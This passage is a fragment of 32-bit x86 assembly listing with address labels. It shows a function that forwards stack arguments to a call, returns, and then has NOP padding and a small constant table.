.L2752:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2758:
    mov edx, dword ptr [ebx + 0xc8]
.L275e:
    mov dword ptr [esp + 0x14], eax
.L2762:
    mov eax, dword ptr [esp + 0x44]
.L2766:
    mov dword ptr [esp + 0x18], edx
.L276a:
    mov dword ptr [esp + 0x10], eax
.L276e:
    mov eax, dword ptr [esp + 0x40]
.L2772:
    mov dword ptr [esp + 0xc], eax
.L2776:
    mov eax, dword ptr [esp + 0x3c]
.L277a:
    mov dword ptr [esp + 8], eax
.L277e:
    mov eax, dword ptr [esp + 0x38]
.L2782:
    mov dword ptr [esp + 4], eax
.L2786:
    mov eax, dword ptr [esp + 0x34]
.L278a:
    mov dword ptr [esp], eax
.L278d:
    call .L11
.L2792:
    add esp, 0x28
.L2795:
    pop ebx
.L2796:
    ret
.L2797:
    nop
.L2798:
    nop
.L2799:
    nop
.L279a:
    nop
.L279b:
    nop
.L279c:
    nop
.L279d:
    nop
.L279e:
    nop
.L279f:
    nop

/* trailing constant table: 16 bytes (all -1 / 0 pairs), kept in place for layout parity */
.Lstage_tail_data:
    .byte 0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00
